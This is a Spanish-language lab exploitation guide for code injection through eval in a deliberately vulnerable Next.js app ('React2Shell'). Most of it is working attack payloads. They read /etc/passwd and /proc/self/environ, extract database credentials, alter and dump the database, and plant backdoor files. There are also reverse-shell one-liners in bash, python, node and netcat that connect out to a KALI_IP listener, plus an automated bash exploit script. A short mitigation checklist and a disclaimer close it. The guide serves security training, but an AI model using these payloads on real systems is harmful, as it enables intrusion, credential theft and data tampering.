# Guia de Explotacion - React2Shell Lab

## Laboratorio de RCE en Next.js Server Actions

---

## 1. Configuracion Inicial

### 1.1 Variables de Entorno (Kali)

```bash
# Configurar objetivo (ajustar IP segun tu red)
export TARGET="http://192.168.1.100:3000"
export KALI_IP="192.168.1.50"
export KALI_PORT="4444"
```

### 1.2 Verificar Conectividad

```bash
# Verificar que el lab esta activo
curl -s -o /dev/null -w "Status: %{http_code}\n" $TARGET

# Escaneo de puertos
nmap -sV -p 3000,5432 ${TARGET%:*}
```

**Salida esperada:**
```
PORT     STATE SERVICE    VERSION
3000/tcp open  http       Node.js
5432/tcp open  postgresql PostgreSQL
```

---

## 2. Reconocimiento del Sistema

### 2.1 Informacion Basica

| Objetivo | Payload |
|----------|---------|
| Hostname | `require("os").hostname()` |
| Usuario | `require("os").userInfo().username` |
| Directorio actual | `process.cwd()` |
| Sistema operativo | `require("os").platform()` |
| Arquitectura | `require("os").arch()` |
| Memoria total | `require("os").totalmem()` |
| CPUs | `require("os").cpus().length` |

### 2.2 Payloads de Reconocimiento

```javascript
// Hostname del servidor
require("os").hostname()

// Usuario actual del proceso
require("os").userInfo().username

// Directorio de trabajo
process.cwd()

// Sistema operativo y version
require("os").platform() + " " + require("os").release()

// Arquitectura del CPU
require("os").arch()

// Memoria total (en MB)
Math.round(require("os").totalmem() / 1024 / 1024) + " MB"

// Numero de CPUs
require("os").cpus().length + " cores"

// Tiempo de actividad del sistema
Math.round(require("os").uptime() / 3600) + " horas"
```

---

## 3. Exploracion del Sistema de Archivos

### 3.1 Listar Directorios

```javascript
// Directorio actual
require("fs").readdirSync(".").join("\n")

// Directorio raiz
require("fs").readdirSync("/").join("\n")

// Directorio /app
require("fs").readdirSync("/app").join("\n")

// Directorio home
require("fs").readdirSync("/home").join("\n")

// Directorio /etc
require("fs").readdirSync("/etc").join("\n")
```

### 3.2 Leer Archivos

```javascript
// /etc/passwd - usuarios del sistema
require("fs").readFileSync("/etc/passwd", "utf8")

// /etc/hosts - configuracion de hosts
require("fs").readFileSync("/etc/hosts", "utf8")

// /etc/os-release - info del SO
require("fs").readFileSync("/etc/os-release", "utf8")

// package.json - dependencias de la app
require("fs").readFileSync("/app/package.json", "utf8")

// Codigo fuente del servidor
require("fs").readFileSync("/app/lib/db.ts", "utf8")

// Variables de entorno en archivo
require("fs").readFileSync("/proc/self/environ", "utf8")
```

### 3.3 Verificar Existencia de Archivos

```javascript
// Verificar si existe un archivo
require("fs").existsSync("/etc/shadow") ? "Existe" : "No existe"

// Obtener info de archivo
JSON.stringify(require("fs").statSync("/etc/passwd"))
```

---

## 4. Ejecucion de Comandos del Sistema

### 4.1 Comandos Basicos

```javascript
// whoami - usuario actual
require("child_process").execSync("whoami").toString()

// id - usuario, grupo y permisos
require("child_process").execSync("id").toString()

// pwd - directorio actual
require("child_process").execSync("pwd").toString()

// ls -la - listar archivos detallado
require("child_process").execSync("ls -la").toString()

// uname -a - info del kernel
require("child_process").execSync("uname -a").toString()

// cat /etc/passwd
require("child_process").execSync("cat /etc/passwd").toString()
```

### 4.2 Comandos de Red

```javascript
// Interfaces de red
require("child_process").execSync("ip addr").toString()

// Tabla de rutas
require("child_process").execSync("ip route").toString()

// Conexiones activas
require("child_process").execSync("netstat -tulpn 2>/dev/null || ss -tulpn").toString()

// Resolver DNS interno
require("child_process").execSync("getent hosts db").toString()

// Ping al servidor de base de datos
require("child_process").execSync("ping -c 2 db").toString()
```

### 4.3 Comandos de Procesos

```javascript
// Listar procesos
require("child_process").execSync("ps aux").toString()

// Procesos del usuario actual
require("child_process").execSync("ps -u $(whoami)").toString()

// Variables de entorno via comando
require("child_process").execSync("env").toString()
```

---

## 5. Acceso a Variables de Entorno

### 5.1 Extraer Credenciales

```javascript
// DATABASE_URL completa (contiene usuario y password)
process.env.DATABASE_URL

// Todas las variables de entorno
JSON.stringify(process.env, null, 2)

// Solo claves de variables
Object.keys(process.env).join("\n")

// Variables relacionadas con DB
Object.entries(process.env).filter(([k]) => k.includes("DB") || k.includes("DATABASE") || k.includes("PG")).map(([k,v]) => k + "=" + v).join("\n")

// NODE_ENV
process.env.NODE_ENV

// PATH del sistema
process.env.PATH
```

**Resultado esperado de DATABASE_URL:**
```
postgresql://labuser:labpass123@db:5432/labdb
```

---

## 6. Acceso a la Base de Datos

### 6.1 Usando psql (si esta disponible)

```javascript
// Verificar si psql esta instalado
require("child_process").execSync("which psql 2>/dev/null || echo 'No instalado'").toString()

// Listar tablas
require("child_process").execSync('psql "$DATABASE_URL" -c "\\dt"').toString()

// Ver estructura de tabla products
require("child_process").execSync('psql "$DATABASE_URL" -c "\\d products"').toString()

// Extraer todos los productos
require("child_process").execSync('psql "$DATABASE_URL" -c "SELECT * FROM products"').toString()

// Contar registros
require("child_process").execSync('psql "$DATABASE_URL" -c "SELECT COUNT(*) FROM products"').toString()

// Listar bases de datos
require("child_process").execSync('psql "$DATABASE_URL" -c "\\l"').toString()

// Version de PostgreSQL
require("child_process").execSync('psql "$DATABASE_URL" -c "SELECT version()"').toString()
```

### 6.2 Manipulacion de Datos

```javascript
// Insertar producto malicioso
require("child_process").execSync('psql "$DATABASE_URL" -c "INSERT INTO products (name, description, price, image) VALUES (\'HACKED\', \'Insertado via RCE\', 0, \'💀\')"').toString()

// Modificar precios
require("child_process").execSync('psql "$DATABASE_URL" -c "UPDATE products SET price = 0.01 WHERE id = 1"').toString()

// Eliminar producto
require("child_process").execSync('psql "$DATABASE_URL" -c "DELETE FROM products WHERE name = \'HACKED\'"').toString()

// Dump de la base de datos
require("child_process").execSync('pg_dump "$DATABASE_URL" 2>/dev/null').toString().slice(0, 3000)
```

### 6.3 Conexion desde Kali

Una vez extraida la DATABASE_URL, conectar directamente desde Kali:

```bash
# Conexion directa (si el puerto 5432 esta expuesto)
psql "postgresql://labuser:labpass123@192.168.1.100:5432/labdb"

# Comandos utiles en psql
\l              # Listar bases de datos
\dt             # Listar tablas
\d products     # Describir tabla
\du             # Listar usuarios
SELECT * FROM products;
\q              # Salir
```

---

## 7. Escalacion de Privilegios

### 7.1 Reconocimiento de Privilegios

```javascript
// Usuario y grupos actuales
require("child_process").execSync("id").toString()

// Verificar sudo
require("child_process").execSync("sudo -l 2>/dev/null || echo 'No sudo'").toString()

// Buscar binarios SUID
require("child_process").execSync("find / -perm -4000 -type f 2>/dev/null | head -20").toString()

// Buscar capabilities
require("child_process").execSync("getcap -r / 2>/dev/null | head -20").toString()

// Verificar si estamos en Docker
require("child_process").execSync("cat /proc/1/cgroup | grep -i docker").toString()

// Ver mounts del sistema
require("child_process").execSync("mount | head -20").toString()
```

### 7.2 Escape de Contenedor Docker

```javascript
// Verificar si docker.sock esta montado
require("child_process").execSync("ls -la /var/run/docker.sock 2>/dev/null || echo 'No docker.sock'").toString()

// Si existe, listar contenedores
require("child_process").execSync("docker ps 2>/dev/null || echo 'No acceso a docker'").toString()

// Verificar privilegios del contenedor
require("child_process").execSync("cat /proc/self/status | grep Cap").toString()

// Verificar si es privileged
require("child_process").execSync("ip link add dummy0 type dummy 2>&1; echo $?").toString()
```

### 7.3 Exploracion de Red Interna

```javascript
// Ver interfaces de red
require("child_process").execSync("ip addr").toString()

// Tabla ARP - otros hosts
require("child_process").execSync("cat /proc/net/arp").toString()

// Resolver hostname del servidor DB
require("child_process").execSync("getent hosts db").toString()

// DNS interno
require("child_process").execSync("cat /etc/resolv.conf").toString()
```

---

## 8. Reverse Shell

### 8.1 Preparar Listener en Kali

```bash
# Terminal 1: Iniciar listener
nc -lvnp 4444

# Alternativa con rlwrap para mejor experiencia
rlwrap nc -lvnp 4444
```

### 8.2 Payloads de Reverse Shell

**Reemplazar `KALI_IP` con tu IP real.**

```javascript
// Opcion 1: Bash reverse shell
require("child_process").exec("bash -c 'bash -i >& /dev/tcp/KALI_IP/4444 0>&1'")

// Opcion 2: Python reverse shell
require("child_process").exec("python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"KALI_IP\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'")

// Opcion 3: Node.js reverse shell
(function(){var net=require("net"),spawn=require("child_process").spawn,client=new net.Socket();client.connect(4444,"KALI_IP",function(){var sh=spawn("/bin/sh",[]);client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});})()

// Opcion 4: Netcat (si tiene -e)
require("child_process").exec("nc KALI_IP 4444 -e /bin/sh")

// Opcion 5: Netcat sin -e
require("child_process").exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 4444 >/tmp/f")
```

### 8.3 Mejorar la Shell

Una vez conectado en Kali:

```bash
# Mejorar TTY con Python
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Configurar terminal
export TERM=xterm
export SHELL=/bin/bash

# Background y configurar stty (Ctrl+Z primero)
stty raw -echo; fg

# Resetear si se corrompe
reset
```

---

## 9. Persistencia

### 9.1 Backdoor en Base de Datos

```javascript
// Crear tabla para comandos
require("child_process").execSync('psql "$DATABASE_URL" -c "CREATE TABLE IF NOT EXISTS cmd_log (id SERIAL, cmd TEXT, output TEXT, ts TIMESTAMP DEFAULT NOW())"').toString()

// Insertar comando ejecutado
require("child_process").execSync('psql "$DATABASE_URL" -c "INSERT INTO cmd_log (cmd, output) VALUES (\'whoami\', \'node\')"').toString()
```

### 9.2 Crear Archivo de Backdoor

```javascript
// Verificar permisos de escritura
require("fs").accessSync("/app", require("fs").constants.W_OK); "Escritura permitida"

// Crear archivo indicador
require("fs").writeFileSync("/app/public/.backdoor", "RCE Active - " + new Date().toISOString())

// Verificar que existe
require("fs").existsSync("/app/public/.backdoor") ? "Backdoor creado" : "Fallo"
```

### 9.3 Cron Jobs

```javascript
// Ver crontab actual
require("child_process").execSync("crontab -l 2>/dev/null || echo 'Sin crontab'").toString()

// Ver cron del sistema
require("child_process").execSync("ls -la /etc/cron.d/ 2>/dev/null").toString()

// Ver cron.daily
require("child_process").execSync("ls -la /etc/cron.daily/ 2>/dev/null").toString()
```

---

## 10. Script Automatizado para Kali

### 10.1 Crear `rce_exploit.sh`

```bash
#!/bin/bash
# rce_exploit.sh - Exploit automatizado React2Shell
# Uso: ./rce_exploit.sh <TARGET_URL>

TARGET=${1:-"http://localhost:3000"}

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

banner() {
    echo -e "${RED}"
    echo "╔═══════════════════════════════════════════╗"
    echo "║       React2Shell RCE Exploit             ║"
    echo "║       Educational Purpose Only            ║"
    echo "╚═══════════════════════════════════════════╝"
    echo -e "${NC}"
}

# Ejecutar payload via curl
run_payload() {
    local payload="$1"
    curl -s "$TARGET" \
        -X POST \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "search=$payload" 2>/dev/null
}

banner

echo -e "${CYAN}[*] Target: $TARGET${NC}\n"

echo -e "${YELLOW}[1] Verificando conectividad...${NC}"
HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET")
if [ "$HTTP_CODE" == "200" ]; then
    echo -e "${GREEN}    ✓ Servidor activo (HTTP $HTTP_CODE)${NC}"
else
    echo -e "${RED}    ✗ Servidor no responde (HTTP $HTTP_CODE)${NC}"
    exit 1
fi

echo -e "\n${YELLOW}[2] Extrayendo informacion del sistema...${NC}"
echo -e "${CYAN}    Hostname:${NC}"
echo '    require("os").hostname()'
echo -e "${CYAN}    Usuario:${NC}"
echo '    require("os").userInfo().username'
echo -e "${CYAN}    Directorio:${NC}"
echo '    process.cwd()'

echo -e "\n${YELLOW}[3] Extrayendo credenciales de BD...${NC}"
echo -e "${CYAN}    DATABASE_URL:${NC}"
echo '    process.env.DATABASE_URL'

echo -e "\n${YELLOW}[4] Payloads de reverse shell:${NC}"
echo -e "${CYAN}    Bash:${NC}"
echo '    require("child_process").exec("bash -c '\''bash -i >& /dev/tcp/KALI_IP/4444 0>&1'\''")'

echo -e "\n${GREEN}[+] Usa estos payloads en el laboratorio web${NC}"
echo -e "${GREEN}[+] O envia via curl al endpoint de busqueda${NC}"
```

### 10.2 Ejecutar

```bash
chmod +x rce_exploit.sh
./rce_exploit.sh http://192.168.1.100:3000
```

---

## 11. Tabla Resumen de Payloads

### Reconocimiento
| Objetivo | Payload |
|----------|---------|
| Hostname | `require("os").hostname()` |
| Usuario | `require("os").userInfo().username` |
| Directorio | `process.cwd()` |
| Sistema | `require("os").platform()` |

### Sistema de Archivos
| Objetivo | Payload |
|----------|---------|
| Listar dir | `require("fs").readdirSync(".").join("\n")` |
| Leer archivo | `require("fs").readFileSync("/etc/passwd","utf8")` |
| Existe archivo | `require("fs").existsSync("/etc/shadow")` |

### Comandos
| Objetivo | Payload |
|----------|---------|
| Ejecutar cmd | `require("child_process").execSync("CMD").toString()` |
| whoami | `require("child_process").execSync("whoami").toString()` |
| id | `require("child_process").execSync("id").toString()` |

### Credenciales
| Objetivo | Payload |
|----------|---------|
| DATABASE_URL | `process.env.DATABASE_URL` |
| Todas ENV | `JSON.stringify(process.env)` |

### Base de Datos
| Objetivo | Payload |
|----------|---------|
| Query SQL | `require("child_process").execSync('psql "$DATABASE_URL" -c "SELECT * FROM products"').toString()` |

---

## 12. Mitigaciones Recomendadas

### Codigo Seguro

```javascript
// ❌ VULNERABLE - NO USAR
const result = eval(userInput);

// ✅ SEGURO - Usar metodos nativos
const filtered = products.filter(p =>
  p.name.toLowerCase().includes(userInput.toLowerCase())
);
```

### Lista de Verificacion

- [ ] Nunca usar `eval()` con input del usuario
- [ ] Nunca usar `Function()` con input del usuario
- [ ] Validar y sanitizar toda entrada
- [ ] Usar prepared statements para SQL
- [ ] Principio de minimo privilegio en contenedores
- [ ] No exponer puertos de base de datos
- [ ] Usar secrets para credenciales (no ENV vars en logs)
- [ ] Implementar WAF y rate limiting
- [ ] Monitorear logs de aplicacion
- [ ] Escanear dependencias regularmente

---

## 13. Referencias

- OWASP Code Injection: https://owasp.org/www-community/attacks/Code_Injection
- CWE-94 Code Injection: https://cwe.mitre.org/data/definitions/94.html
- CWE-95 Eval Injection: https://cwe.mitre.org/data/definitions/95.html
- Node.js Security: https://nodejs.org/en/docs/guides/security/
- Docker Security: https://docs.docker.com/engine/security/

---

## Aviso Legal

**Esta guia es exclusivamente para fines educativos.**

Solo utilizar en:
- Entornos de laboratorio propios
- CTF y competiciones autorizadas
- Pruebas de penetracion con autorizacion escrita
- Investigacion de seguridad responsable

El uso no autorizado de estas tecnicas es ilegal.
